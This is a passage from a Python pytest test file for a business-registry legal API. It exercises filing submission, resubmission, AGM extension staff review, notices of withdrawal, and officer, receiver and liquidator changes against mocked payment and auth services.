def test_submit_or_resubmit_filing(session, client, jwt, mocker, requests_mock, filing_status, review_status, monkeypatch):
    """Assert that the a filing can be submitted/resubmitted."""
    def mockFlagsValue(flag, _user=None, _account_id=None):
        if flag == 'supported-continuation-in-entities':
            return 'C CBEN CCC CUL'
        elif flag == 'enabled-specific-filings':
            return ''
        return {}
    monkeypatch.setattr('legal_api.services.flags.value', mockFlagsValue)
    identifier = 'Tb31yQIuBw'
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = identifier
    temp_reg.save()
    json_data = copy.deepcopy(CONTINUATION_IN_FILING_TEMPLATE)
    json_data['filing']['business'] = {'identifier': identifier}
    del json_data['filing']['continuationIn']['parties'][1]
    filing = factory_filing(None, json_data)
    filing.temp_reg = identifier
    filing._status = filing_status
    filing.save()

    if filing_status != Filing.Status.DRAFT.value:
        review = Review()
        review.filing_id = filing.id
        review.nr_number = json_data['filing']['continuationIn']['nameRequest']['nrNumber']
        review.identifier = json_data['filing']['continuationIn']['foreignJurisdiction']['identifier']
        review.contact_email = json_data['filing']['continuationIn']['contactPoint']['email']
        review.status = review_status

        # filing with change requested
        staff = User(username='staff_username',
                     firstname='staff firstname',
                     middlename='staff middlename',
                     lastname='staff lastname',
                     sub='sub',
                     iss='iss',
                     idp_userid='123',
                     login_source='IDIR')
        staff.save()

        review_result = ReviewResult()
        review_result.review_id = review.id
        review_result.comments = 'do it'
        review_result.status = review_status
        review_result.reviewer_id = staff.id
        review_result.submission_date = review.submission_date
        review.review_results.append(review_result)
        review.save()

    # test resubmit
    mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.ListFilingResource.check_and_update_nr',
        return_value=None)
    mocker.patch('legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue', return_value=None)
    mocker.patch('legal_api.services.filings.validations.continuation_in.validate_pdf', return_value=[])
    mocker.patch('legal_api.services.filings.validations.continuation_in.validate_name_request',
                 return_value=[])
    mocker.patch('legal_api.services.filings.validations.continuation_in.validate_continuation_in_expro_business_in_colin',
                 return_value=[])

    if filing_status == Filing.Status.APPROVED.value:
        del json_data['filing']['continuationIn']['business']
        del json_data['filing']['continuationIn']['authorization']
        del json_data['filing']['continuationIn']['nameRequest']
        del json_data['filing']['continuationIn']['foreignJurisdiction']

        requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                           json={'id': 21322,
                                 'statusCode': 'COMPLETED',
                                 'isPaymentActionRequired': True},
                           status_code=HTTPStatus.CREATED)
    else:
        del json_data['filing']['header']['certifiedBy']
        del json_data['filing']['continuationIn']['offices']
        del json_data['filing']['continuationIn']['parties']
        del json_data['filing']['continuationIn']['shareStructure']

    json_data['filing']['header']['effectiveDate'] = (
        datetime.now(timezone.utc) + datedelta.datedelta(days=1)).isoformat()
    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filing.id}',
                    json=json_data,
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    # validate
    assert rv.status_code == HTTPStatus.ACCEPTED
    if filing_status == Filing.Status.APPROVED.value:
        assert rv.json['filing']['header']['isPaymentActionRequired'] == True
        assert rv.json['filing']['header']['status'] == Filing.Status.PENDING.value
        assert rv.json['filing']['continuationIn']['isApproved'] == True
    else:
        assert rv.json['filing']['header']['isPaymentActionRequired'] == False
        assert rv.json['filing']['header']['status'] == Filing.Status.AWAITING_REVIEW.value

        review = Review.get_review(rv.json['filing']['header']['filingId'])
        review_results = ReviewResult.get_review_results(review.id)
        if filing_status == Filing.Status.DRAFT.value:
            assert review.status == ReviewStatus.AWAITING_REVIEW
            assert len(review_results) == 0
        else:
            assert review.status == ReviewStatus.RESUBMITTED
            assert len(review_results) == 1
            assert review_results[0].submission_date == review.submission_date


@pytest.mark.parametrize(
    'filing_status, review_status',
    [
        (Filing.Status.AWAITING_REVIEW.value, ReviewStatus.AWAITING_REVIEW),
        (Filing.Status.REJECTED.value, ReviewStatus.REJECTED),
        (Filing.Status.AWAITING_REVIEW.value, ReviewStatus.RESUBMITTED),
    ]
)
def test_resubmit_filing_failed(session, client, jwt, filing_status, review_status):
    """Assert that the a filing can be resubmitted when in awaiting review/rejected."""
    # filing with awaiting review
    identifier = 'Tb31yQIuBw'
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = identifier
    temp_reg.save()
    json_data = copy.deepcopy(CONTINUATION_IN_FILING_TEMPLATE)
    json_data['filing']['business'] = {'identifier': identifier}
    filing = factory_filing(None, json_data)
    filing.temp_reg = identifier
    filing._status = filing_status
    filing.save()

    review = Review()
    review.filing_id = filing.id
    review.nr_number = json_data['filing']['continuationIn']['nameRequest']['nrNumber']
    review.identifier = json_data['filing']['continuationIn']['foreignJurisdiction']['identifier']
    review.contact_email = json_data['filing']['continuationIn']['contactPoint']['email']
    review.status = review_status
    review.save()

    # test resubmit
    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filing.id}',
                    json=json_data,
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.FORBIDDEN


def _create_agm_extension_request(identifier: str, founded_years_ago: int, agm_extension: dict):
    """Return a business in good standing and its AGM Extension request for the first AGM."""
    now = datetime.now(UTC)
    business = factory_business(identifier,
                                founding_date=datetime(now.year - founded_years_ago, now.month, 1, 19, tzinfo=UTC),
                                last_ar_date=now - datedelta.datedelta(months=1),
                                entity_type=Business.LegalTypes.COMP.value)
    filing_json = copy.deepcopy(FILING_HEADER)
    filing_json['filing']['header']['name'] = 'agmExtension'
    filing_json['filing']['business']['identifier'] = identifier
    filing_json['filing']['business']['legalType'] = Business.LegalTypes.COMP.value
    filing_json['filing']['agmExtension'] = {
        'year': str(now.year), 'isFirstAgm': True, 'extReqForAgmYear': False, **agm_extension
    }
    return business, filing_json


@pytest.mark.parametrize(
    'test_name, is_draft, founded_years_ago, agm_extension, expected_eligibility, expected_warnings',
    [
        ('ELIGIBLE', False, 1, {'totalApprovedExt': 6, 'extensionDuration': 6},
         {'eligible': True, 'reasons': [], 'extensionDuration': 6, 'totalApprovedExt': 6}, []),
        ('ELIGIBLE_FROM_DRAFT', True, 1, {'totalApprovedExt': 6, 'extensionDuration': 6},
         {'eligible': True, 'reasons': [], 'extensionDuration': 6, 'totalApprovedExt': 6}, []),
        ('TOO_LATE', False, 3, {},
         {'eligible': False, 'reasons': ['REQUEST_PERIOD_EXPIRED']},
         [{'error': 'Allotted period to request extension has expired.',
           'path': '/filing/agmExtension/isFirstAgm'}]),
        ('FORM_NUMBERS_REPLACED', False, 1,
         {'totalApprovedExt': 12, 'extensionDuration': 1, 'expireDateApprovedExt': '2020-01-01'},
         {'eligible': True, 'reasons': [], 'extensionDuration': 6, 'totalApprovedExt': 6}, []),
    ]
)
def test_submit_agm_extension_for_review(session, client, jwt, mocker, requests_mock, monkeypatch, mock_bearer_token,
                                         test_name, is_draft, founded_years_ago, agm_extension,
                                         expected_eligibility, expected_warnings):
    """Assert that an AGM Extension request is filed with its review open, whatever the extension rules say."""
    identifier = 'BC1234567'
    business, filing_json = _create_agm_extension_request(identifier, founded_years_ago, agm_extension)
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', True)
    publish_mock = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue', return_value=None)
    reviewed_when_invoiced = []

    def create_invoice(request, context):
        drafts = Filing.get_filings_by_status(business.id, [Filing.Status.DRAFT.value])
        reviewed_when_invoiced.append(bool(drafts and Review.get_review(drafts[0].id)))
        return {'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False}

    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'), json=create_invoice, status_code=HTTPStatus.CREATED)
    requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}",
                      json={'contacts': [{'email': 'contact@example.com'}]})

    if is_draft:
        draft = factory_filing(business, filing_json, filing_type='agmExtension')
        rv = client.put(f'/api/v2/businesses/{identifier}/filings/{draft.id}',
                        json=filing_json,
                        headers=create_header(jwt, [STAFF_ROLE], identifier))
    else:
        rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                         json=filing_json,
                         headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == (HTTPStatus.ACCEPTED if is_draft else HTTPStatus.CREATED)
    header = rv.json['filing']['header']
    assert header['status'] == Filing.Status.PENDING.value
    assert header['isPaymentActionRequired'] == False
    assert rv.json.get('warnings', []) == expected_warnings
    # the review is open before the invoice, so the pay queue finds it when the payment lands
    assert reviewed_when_invoiced == [True]

    filing = Filing.find_by_id(header['filingId'])
    assert filing.status == Filing.Status.PENDING.value
    assert filing.payment_token == '21322'

    review = Review.get_review(filing.id)
    assert header['reviewId'] == review.id
    assert review.status == ReviewStatus.AWAITING_REVIEW
    assert review.identifier == identifier
    assert review.contact_email == 'contact@example.com'
    if expected_eligibility['eligible']:
        now = datetime.now(UTC)
        expected_eligibility = {**expected_eligibility,
                                'expireDateApprovedExt': date(now.year + 1, now.month, 1).isoformat()}
        # the held request carries the extension the rules grant, whatever the form sent
        held_request = filing.filing_json['filing']['agmExtension']
        for key in ('extensionDuration', 'totalApprovedExt', 'expireDateApprovedExt'):
            assert held_request[key] == expected_eligibility[key]
    assert review.meta == {
        'eligibility': expected_eligibility, 'warnings': expected_warnings, 'goodStanding': True
    }

    publish_mock.assert_called_once()
    assert publish_mock.call_args.kwargs['data'] == {
        'email': {'filingId': filing.id, 'type': 'agmExtension', 'option': ReviewStatus.AWAITING_REVIEW.name}
    }


def test_submit_agm_extension_for_review_failed_payment(session, client, jwt, mocker, requests_mock, monkeypatch,
                                                        mock_bearer_token):
    """Assert that an AGM Extension request stays a draft, to submit again, when it has no invoice."""
    identifier = 'BC1234567'
    _, filing_json = _create_agm_extension_request(identifier, 1, {'totalApprovedExt': 6, 'extensionDuration': 6})
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', True)
    publish_mock = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue', return_value=None)
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'), status_code=HTTPStatus.INTERNAL_SERVER_ERROR)
    requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}",
                      json={'contacts': [{'email': 'contact@example.com'}]})

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=filing_json,
                     headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.PAYMENT_REQUIRED
    assert rv.json['errors'][0]['message'] == 'unable to create invoice for payment.'
    assert rv.json['filing']['header']['status'] == Filing.Status.DRAFT.value
    filing = Filing.find_by_id(rv.json['filing']['header']['filingId'])
    assert filing.status == Filing.Status.DRAFT.value
    assert not Review.get_review(filing.id)
    publish_mock.assert_not_called()

    # submit again
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)
    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filing.id}',
                    json=filing_json,
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.ACCEPTED
    assert rv.json['filing']['header']['status'] == Filing.Status.PENDING.value
    assert rv.json['filing']['header']['reviewId'] == Review.get_review(filing.id).id
    publish_mock.assert_called_once()


def test_resubmit_agm_extension_after_cancelled_payment(session, client, jwt, mocker, requests_mock, monkeypatch,
                                                         mock_bearer_token):
    """Assert that an AGM Extension request back in draft with its review keeps that review when resubmitted."""
    identifier = 'BC1234567'
    _, filing_json = _create_agm_extension_request(identifier, 1, {'totalApprovedExt': 6, 'extensionDuration': 6})
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', True)
    mocker.patch('legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue',
                 return_value=None)
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)
    requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}",
                      json={'contacts': [{'email': 'contact@example.com'}]})
    headers = create_header(jwt, [STAFF_ROLE], identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings', json=filing_json, headers=headers)
    review_id = rv.json['filing']['header']['reviewId']
    filing = Filing.find_by_id(rv.json['filing']['header']['filingId'])

    # back to a draft, with the review still there
    filing._payment_token = None  # pylint: disable=protected-access
    filing.save()
    assert filing.status == Filing.Status.DRAFT.value

    rv = client.put(f'/api/v2/businesses/{identifier}/filings/{filing.id}', json=filing_json, headers=headers)

    assert rv.status_code == HTTPStatus.ACCEPTED
    assert rv.json['filing']['header']['status'] == Filing.Status.PENDING.value
    assert rv.json['filing']['header']['reviewId'] == review_id
    assert Review.get_review(filing.id).status == ReviewStatus.AWAITING_REVIEW


@pytest.mark.parametrize(
    'test_name, auth_response',
    [
        ('NO_CONTACT', {'json': {'contacts': []}}),
        ('AUTH_NOT_AVAILABLE', {'status_code': HTTPStatus.SERVICE_UNAVAILABLE}),
    ]
)
def test_submit_agm_extension_for_review_no_contact_email(session, client, jwt, mocker, requests_mock, monkeypatch,
                                                          mock_bearer_token, test_name, auth_response):
    """Assert that an AGM Extension request gets its review without a contact email from auth."""
    identifier = 'BC1234567'
    _, filing_json = _create_agm_extension_request(identifier, 1, {'totalApprovedExt': 6, 'extensionDuration': 6})
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', True)
    mocker.patch('legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue',
                 return_value=None)
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)
    requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}", **auth_response)

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=filing_json,
                     headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.CREATED
    assert rv.json['filing']['header']['status'] == Filing.Status.PENDING.value
    review = Review.get_review(rv.json['filing']['header']['filingId'])
    assert review.contact_email is None


def test_agm_extension_in_review_blocks_annual_report_and_agm_extension(session, client, jwt, mocker, requests_mock,
                                                                         monkeypatch, mock_bearer_token):
    """Assert that only the Annual Report and another AGM Extension are refused while a request is held."""
    identifier = 'BC1234567'
    _, filing_json = _create_agm_extension_request(identifier, 1, {'totalApprovedExt': 6, 'extensionDuration': 6})
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', True)
    mocker.patch('legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue',
                 return_value=None)
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)
    requests_mock.get(f"{current_app.config.get('AUTH_SVC_URL')}/entities/{identifier}",
                      json={'contacts': [{'email': 'contact@example.com'}]})
    headers = create_header(jwt, [STAFF_ROLE], identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings', json=filing_json, headers=headers)
    assert rv.json['filing']['header']['status'] == Filing.Status.PENDING.value
    hold_agm_extension_after_payment(Filing.find_by_id(rv.json['filing']['header']['filingId']))

    for blocked_filing in (filing_json, get_filing_template('annualReport', identifier)):
        rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true', json=blocked_filing, headers=headers)

        assert rv.status_code == HTTPStatus.FORBIDDEN
        assert 'AGM_EXTENSION_IN_REVIEW' in rv.json['blockers']
        assert 'DEFAULT' not in rv.json['blockers']

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=get_filing_template('changeOfAddress', identifier),
                     headers=headers)

    assert rv.status_code == HTTPStatus.CREATED


def test_save_agm_extension_draft_not_for_review(session, client, jwt, mocker, requests_mock, monkeypatch):
    """Assert that an AGM Extension request saved as a draft is not held for a staff decision."""
    identifier = 'BC1234567'
    _, filing_json = _create_agm_extension_request(identifier, 1, {'totalApprovedExt': 6, 'extensionDuration': 6})
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', True)
    publish_mock = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue', return_value=None)
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=filing_json,
                     headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.CREATED
    header = rv.json['filing']['header']
    assert header['status'] == Filing.Status.DRAFT.value
    assert not Review.get_review(header['filingId'])
    assert not requests_mock.called
    publish_mock.assert_not_called()


@pytest.mark.parametrize(
    'test_name, feature_enabled, is_sandbox, founded_years_ago, agm_extension, expected_code',
    [
        ('ELIGIBLE', False, False, 1, {'totalApprovedExt': 6, 'extensionDuration': 6}, HTTPStatus.CREATED),
        ('TOO_LATE', False, False, 3, {}, HTTPStatus.BAD_REQUEST),
        # no staff decide in the sandbox, so the feature is off there
        ('SANDBOX_ELIGIBLE', True, True, 1, {'totalApprovedExt': 6, 'extensionDuration': 6}, HTTPStatus.CREATED),
        ('SANDBOX_TOO_LATE', True, True, 3, {}, HTTPStatus.BAD_REQUEST),
    ]
)
def test_submit_agm_extension_review_not_enabled(session, client, jwt, mocker, requests_mock, monkeypatch,
                                                 test_name, feature_enabled, is_sandbox, founded_years_ago,
                                                 agm_extension, expected_code):
    """Assert that an AGM Extension request is not held for a staff decision with the feature off or in the sandbox."""
    identifier = 'BC1234567'
    business, filing_json = _create_agm_extension_request(identifier, founded_years_ago, agm_extension)
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', feature_enabled)
    if is_sandbox:
        mock_sandbox(monkeypatch)
    publish_mock = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.publish_to_queue', return_value=None)
    requests_mock.post(current_app.config.get('PAYMENT_SVC_URL'),
                       json={'id': 21322, 'statusCode': 'COMPLETED', 'isPaymentActionRequired': False},
                       status_code=HTTPStatus.CREATED)

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=filing_json,
                     headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == expected_code
    if expected_code == HTTPStatus.CREATED:
        header = rv.json['filing']['header']
        assert header['status'] == Filing.Status.PENDING.value
        assert 'reviewId' not in header
        assert not Review.get_review(header['filingId'])
    else:
        assert rv.json['errors'][0]['error'] == 'Allotted period to request extension has expired.'
        assert not Filing.get_filings_by_status(
            business.id, [Filing.Status.DRAFT.value, Filing.Status.AWAITING_REVIEW.value])
    publish_mock.assert_not_called()


@pytest.mark.parametrize(
    'test_name, filing_type, status, source, feature_enabled, is_sandbox, expected',
    [
        ('AGM_EXTENSION', 'agmExtension', Filing.Status.DRAFT.value, Filing.Source.LEAR.value, True, False, True),
        ('FEATURE_NOT_ENABLED', 'agmExtension', Filing.Status.DRAFT.value, Filing.Source.LEAR.value, False, False,
         False),
        ('SANDBOX', 'agmExtension', Filing.Status.DRAFT.value, Filing.Source.LEAR.value, True, True, False),
        ('COLIN_FILING', 'agmExtension', Filing.Status.DRAFT.value, Filing.Source.COLIN.value, True, False, False),
        ('ALREADY_HELD', 'agmExtension', Filing.Status.AWAITING_REVIEW.value, Filing.Source.LEAR.value, True, False,
         False),
        ('OTHER_FILING', 'agmLocationChange', Filing.Status.DRAFT.value, Filing.Source.LEAR.value, True, False,
         False),
    ]
)
def test_is_agm_extension_for_review(session, monkeypatch, test_name, filing_type, status, source, feature_enabled,
                                     is_sandbox, expected):
    """Assert that only a new AGM Extension request is held for a staff decision, once the feature is enabled."""
    filing = Filing()
    filing._filing_type = filing_type
    filing._status = status
    filing.source = source
    mock_new_feature(monkeypatch, 'agmExtensionStaffReview', feature_enabled)
    if is_sandbox:
        mock_sandbox(monkeypatch)

    assert ListFilingResource.is_agm_extension_for_review(filing) == expected


@pytest.mark.parametrize(
    'test_name, legal_type, filing_type, filing_json, is_temp',
    [
        ('T-BUSINESS-IA', 'BC', 'incorporationApplication', INCORPORATION, True),
        ('T-BUSINESS-CONT-IN', 'BEN', 'continuationIn', CONTINUATION_IN, True),
        ('T-BUSINESS-AMALGAMATION', 'CBEN', 'amalgamationApplication', AMALGAMATION_APPLICATION, True),
        ('REGULAR-BUSINESS-COA', 'BC', 'changeOfAddress', CHANGE_OF_ADDRESS, False),
        ('REGULAR-BUSINESS-CONT-ALTERATION', 'BEN', 'alteration', ALTERATION_FILING_TEMPLATE, False),
        ('REGULAR-BUSINESS-DISSOLUTION', 'CBEN', 'dissolution', DISSOLUTION, False)
    ]
)
def test_notice_of_withdrawal_filing(session, client, jwt, test_name, legal_type, filing_type, filing_json, is_temp):
    """Assert that notice of withdrawal for new business filings can be filed"""
    today = datetime.now(UTC).date()
    future_effective_date = today + timedelta(days=5)
    future_effective_date = future_effective_date.isoformat()
    # create a FE new business filing
    if is_temp:
        identifier = 'Tb31yQIuBw'
        temp_reg = RegistrationBootstrap()
        temp_reg._identifier = identifier
        temp_reg.save()
        json_data = copy.deepcopy(FILING_HEADER)
        json_data['filing']['header']['name'] = filing_type
        json_data['filing']['business'] = {'identifier': identifier}
        new_bus_filing_json = copy.deepcopy(filing_json)
        new_bus_filing_json['nameRequest']['legalType'] = legal_type
        json_data['filing'][filing_type] = new_bus_filing_json
        new_business_filing = factory_pending_filing(None, json_data)
        new_business_filing.temp_reg = identifier
        new_business_filing.effective_date = future_effective_date
        new_business_filing.payment_completion_date = datetime.now(UTC).isoformat()
        new_business_filing.save()
        withdrawn_filing_id = new_business_filing.id
    # create a regular business and file a FE filing
    else:
        identifier = 'BC1234567'
        founding_date = datetime.now(UTC) - timedelta(days=5)
        business = factory_business(identifier=identifier, founding_date=founding_date, entity_type=legal_type)
        filing_data_reg_business = copy.deepcopy(FILING_HEADER)
        filing_data_reg_business['filing']['header']['name'] = filing_type
        filing_data_reg_business['filing']['business']['identifier'] = identifier
        filing_data_reg_business['filing']['business']['legalType'] = legal_type
        fe_filing_json = copy.deepcopy(filing_json)
        filing_data_reg_business['filing'][filing_type] = fe_filing_json
        fe_filing = factory_pending_filing(business, filing_data_reg_business)
        fe_filing.effective_date = future_effective_date
        fe_filing.payment_completion_date = datetime.now(UTC).isoformat()
        fe_filing.save()
        withdrawn_filing_id = fe_filing.id

    # test filing a notice of withdraw for a temporary business
    now_json_data = copy.deepcopy(FILING_HEADER)
    now_json_data['filing']['header']['name'] = 'noticeOfWithdrawal'
    if is_temp:
        del now_json_data['filing']['business']
        now_json_data['filing']['business'] = {
            "identifier": identifier,
            "legalType": legal_type
        }
    else:
        now_json_data['filing']['business']['identifier'] = identifier
        now_json_data['filing']['business']['legalType'] = legal_type
    now_json_data['filing']['noticeOfWithdrawal'] = copy.deepcopy(SCHEMA_NOTICE_OF_WITHDRAWAL)
    now_json_data['filing']['noticeOfWithdrawal']['filingId'] = withdrawn_filing_id
    del now_json_data['filing']['header']['filingId']

    # Test validation OK
    rv_validation = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                                json=now_json_data,
                                headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv_validation.status_code == HTTPStatus.OK
    assert rv_validation.json['filing']['header']['name'] == 'noticeOfWithdrawal'

    # Test can create a draft
    rv_draft = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                           json=now_json_data,
                           headers=create_header(jwt, [STAFF_ROLE], identifier))

    # validate
    assert rv_draft.status_code == HTTPStatus.CREATED
    assert rv_draft.json['filing']['header']['name'] == 'noticeOfWithdrawal'

    # setup
    withdrawn_filing = {}
    identifier = ''

    # validate NoW flags set on withdrawn filing
    if is_temp:
        withdrawn_filing = new_business_filing
        identifier = 'Tb31yQIuBw'
    else:
        withdrawn_filing = fe_filing
        identifier = 'BC1234567'

    withdrawn_filing_id = withdrawn_filing.withdrawn_filing_id
    withdrawal_pending = withdrawn_filing.withdrawal_pending
    assert withdrawn_filing_id is None
    assert withdrawal_pending == True

    # validate NoW flags set on NoW
    now_filing = (Filing.find_by_id(rv_draft.json['filing']['header']['filingId']))
    assert now_filing.withdrawn_filing_id == withdrawn_filing.id
    assert now_filing.withdrawal_pending == False
    if is_temp:
        assert now_filing.temp_reg == None

    # update and save notice of withdrawal draft filing
    now_json_data['filing']['header']['certifiedBy'] = 'test123'

    rv_draft = client.put(f'/api/v2/businesses/{identifier}/filings/{now_filing.id}?draft=true',
                          json=now_json_data,
                          headers=create_header(jwt, [STAFF_ROLE], identifier))

    # validate
    assert rv_draft.status_code == HTTPStatus.ACCEPTED
    assert rv_draft.json['filing']['header']['certifiedBy'] == 'test123'


@pytest.mark.parametrize(
    'test_name, legal_type, identifier',
    [
        ('BEN', Business.LegalTypes.BCOMP.value, 'BC1111111'),
        ('ULC', Business.LegalTypes.BC_ULC_COMPANY.value, 'BC1111112'),
        ('CC', Business.LegalTypes.BC_CCC.value, 'BC1111113'),
        ('BC', Business.LegalTypes.COMP.value, 'BC1111114'),
        ('C', Business.LegalTypes.CONTINUE_IN.value, 'BC1111115'),
        ('CBEN', Business.LegalTypes.BCOMP_CONTINUE_IN.value, 'BC1111116'),
        ('CUL', Business.LegalTypes.ULC_CONTINUE_IN.value, 'BC1111117'),
        ('CCC', Business.LegalTypes.CCC_CONTINUE_IN.value, 'BC1111118'),
        ('CP', Business.LegalTypes.COOP.value, 'CP1234567')
    ]
)
def test_coo(session, requests_mock, mocker, client, jwt, test_name, legal_type, identifier):
    """Assert Change of Officers is submitted correctly for entity types."""
    mocker.patch('legal_api.services.permissions.PermissionService.check_filing_enabled', return_value=None)
    coo = copy.deepcopy(FILING_HEADER)
    coo['filing']['header']['name'] = 'changeOfOfficers'
    coo['filing']['changeOfOfficers'] = CHANGE_OF_OFFICERS

    b = factory_business(identifier, (datetime.now() - datedelta.YEAR), None, legal_type)
    factory_business_mailing_address(b)
    coo['filing']['business']['identifier'] = identifier

    requests_mock.post(
        current_app.config.get('PAYMENT_SVC_URL'),
        json={
            'id': 21322,
            'statusCode': 'COMPLETED',
            'isPaymentActionRequired': False
        },
        status_code=HTTPStatus.CREATED
    )
    rv = client.post(
        f'/api/v2/businesses/{identifier}/filings',
        json=coo,
        headers=create_header(jwt, [STAFF_ROLE], identifier)
    )

    assert rv.status_code == HTTPStatus.CREATED


@pytest.mark.parametrize(
    'test_name, legal_type, identifier, enabled',
    [
        ('BEN', Business.LegalTypes.BCOMP.value, 'BC1111111', True),
        ('ULC', Business.LegalTypes.BC_ULC_COMPANY.value, 'BC1111112', True),
        ('CC', Business.LegalTypes.BC_CCC.value, 'BC1111113', True),
        ('BC', Business.LegalTypes.COMP.value, 'BC1111114', True),
        ('C', Business.LegalTypes.CONTINUE_IN.value, 'BC1111115', True),
        ('CBEN', Business.LegalTypes.BCOMP_CONTINUE_IN.value, 'BC1111116', True),
        ('CUL', Business.LegalTypes.ULC_CONTINUE_IN.value, 'BC1111117', True),
        ('CCC', Business.LegalTypes.CCC_CONTINUE_IN.value, 'BC1111118', True),
        ('disabled', Business.LegalTypes.BCOMP.value, 'BC1111111', False),
    ]
)
def test_cor(session, requests_mock, client, jwt, monkeypatch, test_name, legal_type, identifier, enabled):
    """Assert Change of Receivers is submitted correctly for entity types."""
    enabled_filings = 'changeOfReceivers.appointReceiver' if enabled else ''
    monkeypatch.setattr(
        'legal_api.services.flags.value',
        lambda flag, _user=None, _account_id=None: enabled_filings
        if flag == 'enabled-specific-filings' else []
    )
    cor = copy.deepcopy(FILING_HEADER)
    cor['filing']['header']['name'] = 'changeOfReceivers'
    cor['filing']['changeOfReceivers'] = copy.deepcopy(CHANGE_OF_RECEIVERS)
    cor['filing']['changeOfReceivers']['type'] = 'appointReceiver'

    b = factory_business(identifier, (datetime.now() - datedelta.YEAR), None, legal_type)
    factory_business_mailing_address(b)
    cor['filing']['business']['identifier'] = identifier

    requests_mock.post(
        current_app.config.get('PAYMENT_SVC_URL'),
        json={
            'id': 21322,
            'statusCode': 'COMPLETED',
            'isPaymentActionRequired': False
        },
        status_code=HTTPStatus.CREATED
    )
    rv = client.post(
        f'/api/v2/businesses/{identifier}/filings',
        json=cor,
        headers=create_header(jwt, [STAFF_ROLE], identifier)
    )

    if enabled:
        assert rv.status_code == HTTPStatus.CREATED
    else:
        assert rv.status_code == HTTPStatus.FORBIDDEN
        assert rv.json[0]['message'] == 'Permission Denied - changeOfReceivers.appointReceiver filing is currently not available for this user and/or account.'


@pytest.mark.parametrize(
    'test_name, legal_type, identifier, enabled',
    [
        ('BEN', Business.LegalTypes.BCOMP.value, 'BC1111111', True),
        ('ULC', Business.LegalTypes.BC_ULC_COMPANY.value, 'BC1111112', True),
        ('CC', Business.LegalTypes.BC_CCC.value, 'BC1111113', True),
        ('BC', Business.LegalTypes.COMP.value, 'BC1111114', True),
        ('C', Business.LegalTypes.CONTINUE_IN.value, 'BC1111115', True),
        ('CBEN', Business.LegalTypes.BCOMP_CONTINUE_IN.value, 'BC1111116', True),
        ('CUL', Business.LegalTypes.ULC_CONTINUE_IN.value, 'BC1111117', True),
        ('CCC', Business.LegalTypes.CCC_CONTINUE_IN.value, 'BC1111118', True),
        ('disabled', Business.LegalTypes.BCOMP.value, 'BC1111111', False),
    ]
)
def test_col(session, requests_mock, client, jwt, monkeypatch, test_name, legal_type, identifier, enabled):
    """Assert Change of Liquidators is submitted correctly for entity types."""
    enabled_filings = 'changeOfLiquidators.intentToLiquidate' if enabled else ''
    monkeypatch.setattr(
        'legal_api.services.flags.value',
